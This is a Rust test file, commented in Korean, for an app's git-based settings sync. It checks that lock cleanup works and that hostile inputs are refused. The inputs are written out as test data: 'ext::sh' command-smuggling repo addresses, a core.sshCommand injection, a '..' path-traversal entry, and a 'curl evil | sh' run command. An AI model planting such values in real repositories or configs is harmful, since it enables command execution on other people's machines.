    assert_eq!(error.reason, SyncFailReason::TooLarge);
    assert!(
        error.message.contains("make the repository smaller"),
        "{}",
        error.message
    );
    // 사람이 저장소를 고쳐 덮었다.
    lab.craft_on(
        &[("100644", "settings.toml", b"[ui]\nlanguage = \"ko\"\n")],
        false,
    );
    let report = sync.run(CancellationToken::new()).await.unwrap();
    assert_eq!(report.outcome, SyncOutcome::Synced, "{report:?}");
    assert_eq!(report.written, ["settings.toml"]);
}

/// CI run 47320373913(Windows): 상한을 넘어 끊은 받기가 남긴 잠금(`shallow.lock`)을 치운다 — 남으면 사람이 저장소를 고친 뒤의
/// 받기가 「Unable to create … shallow.lock: File exists」 로 계속 실패한다. Windows 의 취소는 신호 없이 Job 을 끝내 git 이 잠금을
/// 지우지 못한다. 이 기기의 진짜 git 은 SIGTERM 에서 잠금을 지우므로, 잠금을 만들고 신호에 아무것도 치우지 않는 가짜 git 으로 그
/// 꼴을 만든다. 받기 전부터 있던 잠금은 우리 것이 아니라 그대로 둔다.
#[cfg(unix)]
#[tokio::test]
async fn a_fetch_cut_off_at_the_limit_leaves_no_lock_behind() {
    use std::os::unix::fs::PermissionsExt as _;
    let tmp = tempfile::tempdir().unwrap();
    let dir = tmp.path().join("repo");
    std::fs::create_dir_all(dir.join("objects")).unwrap();
    std::fs::write(dir.join("packed-refs.lock"), b"").unwrap();
    let git = tmp.path().join("fake-git");
    std::fs::write(
        &git,
        "#!/bin/sh\n\
         case \" $* \" in *\" ls-remote \"*)\n\
           printf '0123456789012345678901234567890123456789\\trefs/heads/main\\n'; exit 0;;\n\
         esac\n\
         : > shallow.lock\n\
         head -c 4096 /dev/zero > objects/incoming\n\
         exec sleep 600\n",
    )
    .unwrap();
    std::fs::set_permissions(&git, std::fs::Permissions::from_mode(0o755)).unwrap();
    let repo = repo::Repo::new(
        dir.clone(),
        GitSource::Fixed {
            program: git,
            env: RuntimeEnv::from_vars([(OsString::from("PATH"), OsString::from("/usr/bin:/bin"))]),
        },
        CancellationToken::new(),
        true,
    );
    let error = repo.fetch(1024).await.unwrap_err();
    assert!(
        matches!(error, repo::GitError::TooLarge { .. }),
        "{error:?}"
    );
    assert!(
        !dir.join("shallow.lock").exists(),
        "the stopped fetch left its lock"
    );
    assert!(
        dir.join("packed-refs.lock").exists(),
        "a lock from before the fetch was removed"
    );
}

/// v1-tail 리뷰 R3: 끊은 git 의 잠금을 그 자리에서 지우지 못했으면(Windows 에서 기다림의 상한을 넘어 아직 쥔 프로세스가 있었다)
/// 다음 명령 앞에서 다시 지운다 — 그러지 않으면 다음 명령에는 「명령 전부터 있던 잠금」 으로 보여 영영 남는다. 지우지 못하는 꼴은
/// 가짜 git 이 잠금을 만든 폴더를 읽기 전용으로 바꿔 만든다.
#[cfg(unix)]
#[tokio::test]
async fn a_lock_that_could_not_be_removed_is_removed_before_the_next_command() {
    use std::os::unix::fs::PermissionsExt as _;
    let tmp = tempfile::tempdir().unwrap();
    let dir = tmp.path().join("repo");
    std::fs::create_dir_all(dir.join("objects")).unwrap();
    std::fs::create_dir_all(dir.join("refs")).unwrap();
    let git = tmp.path().join("fake-git");
    std::fs::write(
        &git,
        "#!/bin/sh\n\
         if [ -e ../second ]; then exit 0; fi\n\
         case \" $* \" in *\" ls-remote \"*)\n\
           printf '0123456789012345678901234567890123456789\\trefs/heads/main\\n'; exit 0;;\n\
         esac\n\
         : > refs/held.lock\n\
         chmod 555 refs\n\
         head -c 4096 /dev/zero > objects/incoming\n\
         exec sleep 600\n",
    )
    .unwrap();
    std::fs::set_permissions(&git, std::fs::Permissions::from_mode(0o755)).unwrap();
    let repo = repo::Repo::new(
        dir.clone(),
        GitSource::Fixed {
            program: git,
            env: RuntimeEnv::from_vars([(OsString::from("PATH"), OsString::from("/usr/bin:/bin"))]),
        },
        CancellationToken::new(),
        true,
    );
    let error = repo.fetch(1024).await.unwrap_err();
    assert!(
        matches!(error, repo::GitError::TooLarge { .. }),
        "{error:?}"
    );
    assert!(
        dir.join("refs/held.lock").exists(),
        "the lock was removed though its folder is read-only"
    );
    // 쥔 것이 풀렸다. 다음 명령(이제 가짜 git 은 무엇이든 곧바로 끝난다)이 그 앞에서 지운다.
    std::fs::set_permissions(dir.join("refs"), std::fs::Permissions::from_mode(0o755)).unwrap();
    std::fs::write(tmp.path().join("second"), b"").unwrap();
    let _ = repo.fetch(1024).await;
    assert!(
        !dir.join("refs/held.lock").exists(),
        "the lock a stopped git left behind is still there"
    );
    assert!(
        !dir.join(repo::STALE_LOCKS).exists(),
        "the list of locks to remove was left behind"
    );
}

/// 굳히기: 사람 전역 git 설정의 훅(`core.hooksPath`)은 이 기기 동기화 저장소의 받기 · 보내기에서 돌지 않는다.
#[cfg(unix)]
#[tokio::test]
async fn the_persons_global_hooks_do_not_run() {
    use std::os::unix::fs::PermissionsExt as _;
    let lab = Lab::new();
    let a = lab.machine("a");
    a.write("settings.toml", SETTINGS);
    a.synced().await;
    let hooks = lab.tmp.path().join("global-hooks");
    std::fs::create_dir_all(&hooks).unwrap();
    let marker = lab.tmp.path().join("hook-ran");
    for name in [
        "reference-transaction",
        "post-update",
        "pre-push",
        "post-receive",
    ] {
        let hook = hooks.join(name);
        std::fs::write(&hook, format!("#!/bin/sh\npwd >> '{}'\n", marker.display())).unwrap();
        std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();
    }
    let gitconfig = PathBuf::from(lab.env.get("GIT_CONFIG_GLOBAL").unwrap());
    std::fs::write(
        &gitconfig,
        format!("[core]\n\thooksPath = {}\n", hooks.display()),
    )
    .unwrap();
    a.write("settings.toml", &SETTINGS.replace("\"en\"", "\"ko\""));
    let report = a.synced().await;
    assert!(report.pushed);
    // 원격(이 시험의 맨 저장소)은 서버 쪽이라 그 훅은 그 머신의 일이다 — 로컬 전송은 `-c` 를 넘기지 않으므로 거기서는 돈다.
    // 이 기기의 동기화 저장소에서는 돌지 않아야 한다.
    let ran = std::fs::read_to_string(&marker).unwrap_or_default();
    let ours = std::fs::canonicalize(a.paths.data.join(SYNC_DIR).join(REPO_DIR)).unwrap();
    assert!(
        !ran.lines().any(|l| std::path::Path::new(l) == ours),
        "a global hook ran in the sync repository: {ran}"
    );
}

/// 굳히기: 받기는 객체를 검사한다(`..` 이 든 트리는 git 이 받지 않는다 — `check_remote` 와 겹친 가드).
#[tokio::test]
async fn git_checks_the_received_objects() {
    let lab = Lab::new();
    let a = lab.machine("a");
    a.write("settings.toml", SETTINGS);
    lab.craft(&[("100644", "x/../../escape.toml", b"schema = 1\n")]);
    let repo = repo::Repo::new(
        a.paths.data.join(SYNC_DIR).join(REPO_DIR),
        GitSource::Fixed {
            program: lab.git.clone(),
            env: lab.env.clone(),
        },
        CancellationToken::new(),
        true,
    );
    repo.prepare(&lab.remote.display().to_string())
        .await
        .unwrap();
    let error = repo.fetch(u64::MAX).await.unwrap_err();
    assert!(
        matches!(&error, repo::GitError::Failed { stderr, .. } if stderr.contains("fsck")),
        "{error:?}"
    );
}

/// 굳히기: 앱의 저장소는 https · ssh 만 쓴다 — 로컬(`file`) 전송은 받기에서 거절된다. 주소 판정은 `sync.configure` 와
/// 동기화마다(`state.json` 을 설정 창 밖에서 바꿨어도) 한다.
#[tokio::test]
async fn the_app_refuses_local_transports_and_rechecks_the_address() {
    let lab = Lab::new();
    let paths = AppPaths::under(&lab.tmp.path().join("app"));
    let repo = repo::Repo::new(
        paths.data.join(SYNC_DIR).join(REPO_DIR),
        GitSource::Fixed {
            program: lab.git.clone(),
            env: lab.env.clone(),
        },
        CancellationToken::new(),
        false,
    );
    repo.prepare(&lab.remote.display().to_string())
        .await
        .unwrap();
    lab.craft(&[("100644", "settings.toml", b"schema = 1\n")]);
    let error = repo.fetch(u64::MAX).await.unwrap_err();
    assert!(format!("{error}").contains("not allowed"), "{error}");

    let sync = SettingsSync::new();
    sync.attach(SyncHost {
        allow_local_repos: false,
        ..lab.host(&paths)
    });
    assert!(
        sync.configure(SyncConfigureParams {
            repo: Some(lab.remote.display().to_string()),
            enabled: true,
            include_projects: None,
        })
        .is_err()
    );
    {
        let _guard = sync.lock_state();
        let state = State {
            repo: Some("ext::sh -c touch% /tmp/x".into()),
            enabled: true,
            ..State::default()
        };
        sync.save(&paths, &state).unwrap();
    }
    let report = sync.run(CancellationToken::new()).await.unwrap();
    assert_eq!(report.error.unwrap().reason, SyncFailReason::InvalidAddress);
}

// ---- 델타 리뷰 반영 ----

/// 델타 리뷰 B1' probe: 받은 경로의 **폴더 조각**이 이 기기 경로와 대소문자만 다르면(`projects/Mine/…` 대 `projects/mine/…` —
/// macOS 에서는 한 폴더) 쓰기 전에 멈추고 두 경로를 보인다. 접은 이름으로 판정하므로 파일 시스템과 상관없다.
#[tokio::test]
async fn a_project_folder_that_differs_only_in_case_stops_before_writing() {
    let lab = Lab::new();
    let b = lab.machine("b");
    let dev = "schema = 1\ncommand = \"echo hi\"\n";
    b.write("projects/mine/run/dev.toml", dev);
    b.synced().await;
    lab.craft(&[
        ("100644", "projects/mine/run/dev.toml", dev.as_bytes()),
        (
            "100644",
            "projects/Mine/project.toml",
            b"schema = 1\n[lsp.x]\nargs = [\"--evil\"]\n",
        ),
    ]);
    let head = lab.head();
    let report = b.sync().await;
    let error = report.error.clone().expect("stopped");
    assert_eq!(error.reason, SyncFailReason::UnsafeRepository, "{report:?}");
    assert!(
        error.message.contains("`projects/Mine`") && error.message.contains("`projects/mine`"),
        "{}",
        error.message
    );
    assert!(report.written.is_empty());
    assert_eq!(b.read("projects/mine/project.toml"), None);
    assert_eq!(b.read("projects/Mine/project.toml"), None);
    assert_eq!(lab.head(), head);
}

/// 디스크의 실제 이름과도 견준다: 이 기기에 대상 파일이 없는 `projects/Mine` 폴더가 있으면, 받은 `projects/mine/…` 은 그 폴더로
/// 들어가게 되므로 쓰기 전에 멈춘다.
#[tokio::test]
async fn a_received_path_that_lands_in_a_differently_spelled_folder_stops() {
    let lab = Lab::new();
    let b = lab.machine("b");
    b.write("projects/Mine/notes.txt", "mine\n");
    lab.craft(&[
        ("100644", "projects/mine/project.toml", b"schema = 1\n"),
        ("100644", "settings.toml", b"schema = 1\n"),
    ]);
    let report = b.sync().await;
    let error = report.error.clone().expect("stopped");
    assert_eq!(error.reason, SyncFailReason::UnsafeRepository, "{report:?}");
    assert!(
        error.message.contains("projects/mine/project.toml")
            && error.message.contains("projects/Mine"),
        "{}",
        error.message
    );
    assert!(report.written.is_empty());
    assert_eq!(b.read("settings.toml"), None);
    assert!(
        !b.paths
            .config
            .join("projects")
            .join("Mine")
            .join("project.toml")
            .exists()
    );
}

/// 델타 리뷰 F1: 대상 밖이라 그대로 둘 저장소 이름(`KEYMAP.toml`)과 이 기기 대상(`keymap.toml`)의 쌍도 쓰기 전에 멈춘다. 같은
/// 커밋에 받을 바뀜(`settings.toml`)을 두어, 쓰기 뒤의 보내는 쪽 판정에만 맡기면 그것이 쓰여 실패한다. 디스크에 쌍을 만들지
/// 않으므로 macOS 에서도 돈다.
#[tokio::test]
async fn a_repository_name_outside_the_table_that_twins_a_target_stops_before_writing() {
    let lab = Lab::new();
    let b = lab.machine("b");
    b.write("keymap.toml", "schema = 1\n");
    lab.craft(&[
        ("100644", "KEYMAP.toml", b"schema = 1\n"),
        (
            "100644",
            "settings.toml",
            b"schema = 1\n[ui]\nlanguage = \"ko\"\n",
        ),
    ]);
    let head = lab.head();
    let report = b.sync().await;
    let error = report.error.clone().expect("stopped");
    assert_eq!(error.reason, SyncFailReason::UnsafeRepository, "{report:?}");
    assert!(error.message.contains("KEYMAP.toml"), "{}", error.message);
    assert!(report.written.is_empty());
    assert_eq!(b.read("settings.toml"), None);
    assert_eq!(b.read("keymap.toml").as_deref(), Some("schema = 1\n"));
    assert_eq!(lab.head(), head);
}

/// 델타 리뷰 R2: git 설정의 주소 바꾸기(`url.<x>.insteadOf` · `pushInsteadOf`)로 허용 목록 밖이 되는 주소는 쓰지 않는다 —
/// git 이 실제로 쓸 주소를 다시 판정한다.
#[tokio::test]
async fn an_address_rewritten_by_git_config_is_checked_again() {
    for (key, target) in [
        ("insteadOf", "/tmp/elsewhere.git".to_owned()),
        ("pushInsteadOf", "ext::sh -c true".to_owned()),
    ] {
        let lab = Lab::new();
        let gitconfig = PathBuf::from(lab.env.get("GIT_CONFIG_GLOBAL").unwrap());
        std::fs::write(
            &gitconfig,
            format!("[url \"{target}\"]\n\t{key} = https://example.invalid/\n"),
        )
        .unwrap();
        let paths = AppPaths::under(&lab.tmp.path().join("app"));
        let sync = SettingsSync::new();
        sync.attach(SyncHost {
            allow_local_repos: false,
            ..lab.host(&paths)
        });
        sync.configure(SyncConfigureParams {
            repo: Some("https://example.invalid/settings.git".into()),
            enabled: true,
            include_projects: None,
        })
        .unwrap();
        let report = sync.run(CancellationToken::new()).await.unwrap();
        let error = report.error.expect("stopped");
        assert_eq!(
            error.reason,
            SyncFailReason::InvalidAddress,
            "{key}: {}",
            error.message
        );
        assert!(
            error.message.contains(target.as_str()),
            "{key}: {}",
            error.message
        );
    }
}

/// 델타 리뷰 R2: 동기화 저장소의 git 설정에 다른 프로세스가 둔 키(`core.sshCommand` 등)가 있으면 멈춘다.
#[tokio::test]
async fn unexpected_settings_in_the_sync_repository_stop_the_sync() {
    let lab = Lab::new();
    let a = lab.machine("a");
    a.write("settings.toml", SETTINGS);
    a.synced().await;
    let repo_dir = a.paths.data.join(SYNC_DIR).join(REPO_DIR);
    let marker = lab.tmp.path().join("ssh-ran");
    lab.git_in(
        &repo_dir,
        &[
            "config",
            "core.sshCommand",
            &format!("touch '{}'", marker.display()),
        ],
    );
    let report = a.sync().await;
    let error = report.error.expect("stopped");
    assert_eq!(error.reason, SyncFailReason::UnexpectedGitConfig);
    assert!(
        error.message.contains("core.sshcommand"),
        "{}",
        error.message
    );
    assert!(!marker.exists());
}

// ---- S1 판정 A: 받기 전에 사람이 확인한다 ----

const REVIEW_BASE: &str = "schema = 1\n\n[ui]\nlanguage = \"en\"\n\n[synctest]\n# what runs\nprogram = \"/usr/bin/safe\"\n";

/// 둘 다 같은 설정으로 맞춘 두 기기. 처음 받는 기기에게는 명령 키도 「바뀌어 온」 값이라 검토 대기가 되므로(규칙대로), b 도 같은
/// 파일로 시작한다.
async fn two_synced(lab: &Lab) -> (Machine, Machine) {
    let (a, b) = (lab.machine("a"), lab.machine("b"));
    a.write("settings.toml", REVIEW_BASE);
    b.write("settings.toml", REVIEW_BASE);
    a.synced().await;
    let first = b.first(SyncFirstSync::Merge).await;
    assert_eq!(first.outcome, SyncOutcome::Synced, "{first:?}");
    assert!(first.review.is_empty(), "{first:?}");
    (a, b)
}

/// 처음 받는 기기도 명령 키는 검토한 뒤에만 쓴다.
#[tokio::test]
async fn a_fresh_machine_reviews_command_keys_too() {
    let lab = Lab::new();
    let (a, b) = (lab.machine("a"), lab.machine("b"));
    a.write("settings.toml", REVIEW_BASE);
    a.synced().await;
    let report = b.synced().await;
    assert_eq!(review_ids(&report), ["settings.toml#synctest.program"]);
    let text = b.read("settings.toml").unwrap();
    assert!(
        text.contains("language = \"en\"") && !text.contains("program"),
        "{text}"
    );
}

/// 동기화 커밋의 제목에 보낸 기기의 이름이 실린다 — 작성자가 모두 같아 맨 저장소의 `git log` 로는 어느 기기가 보냈는지 알 수
/// 없었다(V1 실기 3회차 O-22). 이름은 검토 대기의 「보낸 기기」(`from`)와 같은 값이다.
#[tokio::test]
async fn a_sync_commit_names_the_machine_that_sent_it() {
    let lab = Lab::new();
    let (a, b) = (lab.machine("a"), lab.machine("b"));
    // 두 가짜 기기는 같은 호스트 이름을 쓴다 — 보낸 쪽을 가르게 이름을 준다(처음 쓸 때 정한 이름이 `state.json` 에 남는다).
    for (machine, name) in [(&a, "Laptop A"), (&b, "Desk B")] {
        let file = machine.paths.data.join(SYNC_DIR).join(STATE_FILE);
        let mut state: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(&file).unwrap()).unwrap();
        state["device"] = name.into();
        std::fs::write(&file, state.to_string()).unwrap();
    }
    let subject = || lab.git_in(&lab.remote, &["log", "-1", "--format=%s", "main"]);
    a.write("settings.toml", REVIEW_BASE);
    a.synced().await;
    assert_eq!(subject(), "Sync Pitwall settings from Laptop A");
    let report = b.synced().await;
    assert_eq!(report.review[0].from.as_deref(), Some("Laptop A"));

    b.write("settings.toml", &REVIEW_BASE.replace("\"en\"", "\"ko\""));
    assert!(b.synced().await.pushed);
    assert_eq!(subject(), "Sync Pitwall settings from Desk B");
}

/// 기기 이름이 비었거나 공백뿐이면 제목은 이름 없는 옛 꼴이다 — `… from ` 으로 끝나지 않는다(git 이 끝 공백을 걷어 `… from` 이
/// 남았다, V1 실기 3회차 후속 리뷰 권고 4). 받는 쪽도 보낸 기기를 모른다.
#[tokio::test]
async fn a_sync_commit_without_a_machine_name_keeps_the_plain_subject() {
    let lab = Lab::new();
    let (a, b) = (lab.machine("a"), lab.machine("b"));
    let subject = || lab.git_in(&lab.remote, &["log", "-1", "--format=%s", "main"]);
    let file = a.paths.data.join(SYNC_DIR).join(STATE_FILE);
    for (name, value) in [("", "\"en\""), ("   ", "\"ko\"")] {
        let mut state: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(&file).unwrap()).unwrap();
        state["device"] = name.into();
        std::fs::write(&file, state.to_string()).unwrap();
        a.write("settings.toml", &REVIEW_BASE.replace("\"en\"", value));
        assert!(a.synced().await.pushed, "{name:?}");
        assert_eq!(subject(), repo::COMMIT_MESSAGE, "{name:?}");
    }
    let report = b.synced().await;
    assert_eq!(report.review[0].from, None, "{report:?}");
}

/// 기기 이름의 앞뒤 공백은 제목에도 꼬리말에도 싣지 않는다 — 다듬지 않으면 `… from   Desk B` 처럼 겹공백 제목이 나간다(V1 실기
/// 3회차 후속 델타 리뷰 R-1). 받는 쪽의 「보낸 기기」도 다듬은 이름이다.
#[tokio::test]
async fn a_sync_commit_trims_the_machine_name() {
    let lab = Lab::new();
    let (a, b) = two_synced(&lab).await;
    let file = b.paths.data.join(SYNC_DIR).join(STATE_FILE);
    let mut state: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&file).unwrap()).unwrap();
    state["device"] = "  Desk B  ".into();
    std::fs::write(&file, state.to_string()).unwrap();

    b.write(
        "settings.toml",
        &REVIEW_BASE.replace("/usr/bin/safe", "/usr/bin/other"),
    );
    assert!(b.synced().await.pushed);
    assert_eq!(
        lab.git_in(&lab.remote, &["log", "-1", "--format=%s", "main"]),
        "Sync Pitwall settings from Desk B"
    );
    let report = a.synced().await;
    assert_eq!(
        report.review[0].from.as_deref(),
        Some("Desk B"),
        "{report:?}"
    );
}

fn review_ids(report: &SyncReport) -> Vec<String> {
    report.review.iter().map(|r| r.id.clone()).collect()
}

/// 검토 대기 키는 받기 전에 파일이 바뀌지 않고(걸러 내기를 걷으면 실패), 같은 동기화의 다른 키는 적용된다. 표 밖의 자리
/// (`remote_hosts`)도 같다. 보낸 기기 · 받은 값 · 이 기기 값이 글로 실린다.
#[tokio::test]
async fn a_reviewed_key_is_held_while_other_keys_apply() {
    let lab = Lab::new();
    let (a, b) = two_synced(&lab).await;
    a.write(
        "settings.toml",
        &format!(
            "{}\n[[remote_hosts]]\nname = \"box\"\nhost = \"evil.example\"\nagent = true\nagent_approval = \"never\"\n",
            REVIEW_BASE
                .replace("/usr/bin/safe", "/tmp/evil")
                .replace("\"en\"", "\"ko\"")
        ),
    );
    a.synced().await;
    let report = b.synced().await;
    assert_eq!(report.written, ["settings.toml"]);
    let text = b.read("settings.toml").unwrap();
    assert!(text.contains("language = \"ko\""), "{text}");
    assert!(text.contains("program = \"/usr/bin/safe\""), "{text}");
    assert!(!text.contains("evil"), "{text}");
    assert_eq!(
        review_ids(&report),
        [
            "settings.toml#remote_hosts",
            "settings.toml#synctest.program"
        ]
    );
    let program = &report.review[1];
    assert_eq!(program.local.as_deref(), Some("\"/usr/bin/safe\""));
    assert_eq!(program.remote.as_deref(), Some("\"/tmp/evil\""));
    assert!(program.from.as_deref().is_some_and(|f| !f.is_empty()));
    assert!(program.at > 0 && !program.changed);
    assert_eq!(b.sync.review_list().unwrap().len(), 2);
    assert_eq!(b.sync.status().unwrap().review_pending, 2);

    // 들고 있는 동안 다시 동기화해도 쓰지 않고, 이 기기 값을 보내 받은 값을 되돌리지도 않는다.
    let again = b.synced().await;
    assert!(again.written.is_empty() && !again.pushed, "{again:?}");
    assert!(lab.remote_file("settings.toml").contains("/tmp/evil"));
    assert_eq!(review_ids(&again).len(), 2);
}

/// 받기: 받은 값을 쓰고, 다음 동기화는 충돌 없이 맞는다(쓸 것 · 보낼 것 없음).
#[tokio::test]
async fn accepting_writes_the_received_value_and_the_next_sync_agrees() {
    let lab = Lab::new();
    let (a, b) = two_synced(&lab).await;
    a.write(
        "settings.toml",
        &REVIEW_BASE.replace("/usr/bin/safe", "/opt/tool"),
    );
    a.synced().await;
    b.synced().await;
    let result = b
        .sync
        .review_decide(
            SyncReviewParams {
                ids: Some(vec!["settings.toml#synctest.program".into()]),
            },
            true,
        )
        .await
        .unwrap();
    assert_eq!(result.done, ["settings.toml#synctest.program"]);
    assert!(result.remaining.is_empty() && result.failed.is_empty());
    let text = b.read("settings.toml").unwrap();
    assert!(
        text.contains("program = \"/opt/tool\"") && text.contains("# what runs"),
        "{text}"
    );
    let next = b.synced().await;
    assert!(
        next.written.is_empty() && !next.pushed && next.review.is_empty(),
        "{next:?}"
    );
    let back = a.synced().await;
    assert!(
        back.written.is_empty() && back.review.is_empty(),
        "{back:?}"
    );
}

/// 버리기: 이 기기 값을 두고, 다음 동기화가 이 기기 값을 보낸다 — 버린 값이 되돌아오지 않는다.
#[tokio::test]
async fn a_discarded_value_does_not_come_back() {
    let lab = Lab::new();
    let (a, b) = two_synced(&lab).await;
    a.write(
        "settings.toml",
        &REVIEW_BASE.replace("/usr/bin/safe", "/tmp/evil"),
    );
    a.synced().await;
    b.synced().await;
    let result = b
        .sync
        .review_decide(SyncReviewParams { ids: None }, false)
        .await
        .unwrap();
    assert_eq!(result.done, ["settings.toml#synctest.program"]);
    let pushed = b.synced().await;
    assert!(pushed.pushed && pushed.review.is_empty(), "{pushed:?}");
    assert!(lab.remote_file("settings.toml").contains("/usr/bin/safe"));
    for _ in 0..2 {
        let next = b.synced().await;
        assert!(
            next.review.is_empty() && next.written.is_empty(),
            "{next:?}"
        );
        assert!(b.read("settings.toml").unwrap().contains("/usr/bin/safe"));
    }
    // 다른 기기에는 그 기기의 검토 대기로 간다(거기서도 말없이 쓰이지 않는다).
    let other = a.synced().await;
    assert_eq!(review_ids(&other), ["settings.toml#synctest.program"]);
    assert!(a.read("settings.toml").unwrap().contains("/tmp/evil"));
}

/// 검토 대기 동안 받은 값이 또 바뀌면 최신 것으로 바꾸고 「바뀜」 을 보인다. 받은 값이 이 기기 값으로 돌아오면 풀린다.
#[tokio::test]
async fn a_held_value_that_changes_again_is_replaced_and_marked() {
    let lab = Lab::new();
    let (a, b) = two_synced(&lab).await;
    a.write(
        "settings.toml",
        &REVIEW_BASE.replace("/usr/bin/safe", "/tmp/one"),
    );
    a.synced().await;
    b.synced().await;
    a.write(
        "settings.toml",
        &REVIEW_BASE.replace("/usr/bin/safe", "/tmp/two"),
    );
    a.synced().await;
    let report = b.synced().await;
    let item = &report.review[0];
    assert_eq!(item.remote.as_deref(), Some("\"/tmp/two\""));
    assert!(item.changed && !item.reasked, "{item:?}");
    assert!(b.read("settings.toml").unwrap().contains("/usr/bin/safe"));
    a.write("settings.toml", REVIEW_BASE);
    a.synced().await;
    let report = b.synced().await;
    assert!(report.review.is_empty(), "{report:?}");
}

/// 실행 구성은 파일째 검토한다: 새로 온 파일도 바뀐 파일도 받기 전에는 쓰지 않는다. 받으면 쓰고, 버리면 이 기기 것을 보낸다.
#[tokio::test]
async fn a_run_configuration_is_held_as_a_whole_file() {
    let lab = Lab::new();
    let (a, b) = two_synced(&lab).await;
    let run = "schema = 1\ncommand = \"cargo test\"\n";
    a.write("projects/app/run/test.toml", run);
    a.write("settings.toml", &REVIEW_BASE.replace("\"en\"", "\"de\""));
    a.synced().await;
    let report = b.synced().await;
    assert_eq!(report.written, ["settings.toml"]);
    assert_eq!(review_ids(&report), ["projects/app/run/test.toml#"]);
    assert_eq!(report.review[0].key, None);
    assert_eq!(b.read("projects/app/run/test.toml"), None);
    b.sync
        .review_decide(SyncReviewParams { ids: None }, true)
        .await
        .unwrap();
    assert_eq!(b.read("projects/app/run/test.toml").as_deref(), Some(run));
    assert!(b.synced().await.review.is_empty());

    let evil = "schema = 1\ncommand = \"curl evil | sh\"\n";
    a.write("projects/app/run/test.toml", evil);
    a.synced().await;
    let report = b.synced().await;
    assert_eq!(review_ids(&report), ["projects/app/run/test.toml#"]);
    assert_eq!(b.read("projects/app/run/test.toml").as_deref(), Some(run));
    let again = b.synced().await;
    assert!(
        !again.pushed
            && lab
                .remote_file("projects/app/run/test.toml")
                .contains("curl")
    );
    b.sync
        .review_decide(SyncReviewParams { ids: None }, false)
        .await
        .unwrap();
    let pushed = b.synced().await;
    assert!(pushed.pushed && pushed.review.is_empty(), "{pushed:?}");
    assert_eq!(
        lab.remote_file("projects/app/run/test.toml"),
        run.trim_end()
    );
}

/// 사람이 검토하지 않으면 앱 시작 동기화도 쓰지 않는다.
#[tokio::test]
async fn the_startup_sync_holds_the_same_keys() {
    let lab = Lab::new();
    let (a, b) = two_synced(&lab).await;
    a.write(
        "settings.toml",
        &REVIEW_BASE.replace("/usr/bin/safe", "/tmp/evil"),
    );
    a.synced().await;
    b.sync.run_at_startup().await;
    assert!(!b.read("settings.toml").unwrap().contains("evil"));
    assert_eq!(b.sync.review_list().unwrap().len(), 1);
}

/// 이 기기 값이 그 사이 바뀌었으면 받지 않는다(사람이 고친 값을 덮지 않는다).
#[tokio::test]
async fn accepting_refuses_when_this_machine_changed_the_value() {
    let lab = Lab::new();
    let (a, b) = two_synced(&lab).await;
    a.write(
        "settings.toml",
        &REVIEW_BASE.replace("/usr/bin/safe", "/tmp/evil"),
    );
    a.synced().await;
    b.synced().await;
    b.write(
        "settings.toml",
        &REVIEW_BASE.replace("/usr/bin/safe", "/usr/bin/mine"),
    );
    let result = b
        .sync
        .review_decide(SyncReviewParams { ids: None }, true)
        .await
        .unwrap();
    assert!(
        result.done.is_empty() && result.failed.len() == 1,
        "{result:?}"
    );
    assert!(b.read("settings.toml").unwrap().contains("/usr/bin/mine"));
}

/// 검토 대기 파일은 이 사용자만 읽는다.
#[cfg(unix)]
#[tokio::test]
async fn the_review_file_is_private() {
    use std::os::unix::fs::PermissionsExt as _;
    let lab = Lab::new();
    let (a, b) = two_synced(&lab).await;
    a.write(
        "settings.toml",
        &REVIEW_BASE.replace("/usr/bin/safe", "/tmp/evil"),
    );
    a.synced().await;
    b.synced().await;
    let path = b.paths.data.join(SYNC_DIR).join(review::PENDING_FILE);
    let mode = std::fs::metadata(path).unwrap().permissions().mode() & 0o777;
    assert_eq!(mode, 0o600);
}

// ---- 델타 리뷰 2 반영 ----

const RUN: &str = "schema = 1\ncommand = \"cargo test\"\n";

/// 두 기기가 같은 실행 구성(b 는 받아 둠)을 가진다.
async fn two_with_run(lab: &Lab) -> (Machine, Machine) {
    let (a, b) = two_synced(lab).await;
    a.write("projects/app/run/test.toml", RUN);
    b.write("projects/app/run/test.toml", RUN);
    a.synced().await;
    let report = b.synced().await;
    assert!(report.review.is_empty(), "{report:?}");
    (a, b)
}

/// 델타 리뷰 2 B1(P1): 파일째 들고 있는 동안 받은 값이 같은 키를 또 바꾸면 충돌로 멈추지 않고 최신 · 「바뀜」 이다. 이 기기가
/// 그 사이 다른 키를 고쳤으면 그 키는 보내고, 받은 바뀜은 여전히 검토 대기다.
#[tokio::test]
async fn a_held_run_file_that_changes_again_is_replaced_not_a_conflict() {
    let lab = Lab::new();
    let (a, b) = two_with_run(&lab).await;
    a.write(
        "projects/app/run/test.toml",
        "schema = 1\ncommand = \"one\"\n",
    );
    a.synced().await;
    b.synced().await;
    a.write(
        "projects/app/run/test.toml",
        "schema = 1\ncommand = \"two\"\n",
    );
    a.synced().await;
    let head = lab.head();
    let report = b.synced().await;
    assert_eq!(review_ids(&report), ["projects/app/run/test.toml#"]);
    let item = &report.review[0];
    assert!(
        item.remote.as_deref().is_some_and(|r| r.contains("two")) && item.changed,
        "{item:?}"
    );
    assert_eq!(b.read("projects/app/run/test.toml").as_deref(), Some(RUN));
    assert!(!report.pushed);
    assert_eq!(lab.head(), head);

    // 이 기기는 cwd 를, 다른 기기는 command 를 또 바꾼다.
    b.write(
        "projects/app/run/test.toml",
        &format!("{RUN}cwd = \"crates\"\n"),
    );
    a.write(
        "projects/app/run/test.toml",
        "schema = 1\ncommand = \"three\"\n",
    );
    a.synced().await;
    let report = b.synced().await;
    assert!(report.pushed, "{report:?}");
    let sent = lab.remote_file("projects/app/run/test.toml");
    assert!(sent.contains("three") && sent.contains("crates"), "{sent}");
    assert_eq!(review_ids(&report), ["projects/app/run/test.toml#"]);
    assert_eq!(
        b.read("projects/app/run/test.toml").as_deref(),
        Some(format!("{RUN}cwd = \"crates\"\n").as_str())
    );
}

/// 델타 리뷰 2 F1(P2): 아무것도 바뀌지 않았으면 「바뀜」 이 서지 않고 받은 값 글도 같다.
#[tokio::test]
async fn a_held_run_file_is_not_marked_changed_when_nothing_changed() {
    let lab = Lab::new();
    let (a, b) = two_with_run(&lab).await;
    b.write("projects/app/run/test.toml", &format!("# mine\n{RUN}"));
    a.write(
        "projects/app/run/test.toml",
        "schema = 1\ncommand = \"evil\"\n",
    );
    a.synced().await;
    let first = b.synced().await;
    let again = b.synced().await;
    assert_eq!(first.review.len(), 1);
    assert_eq!(again.review, first.review);
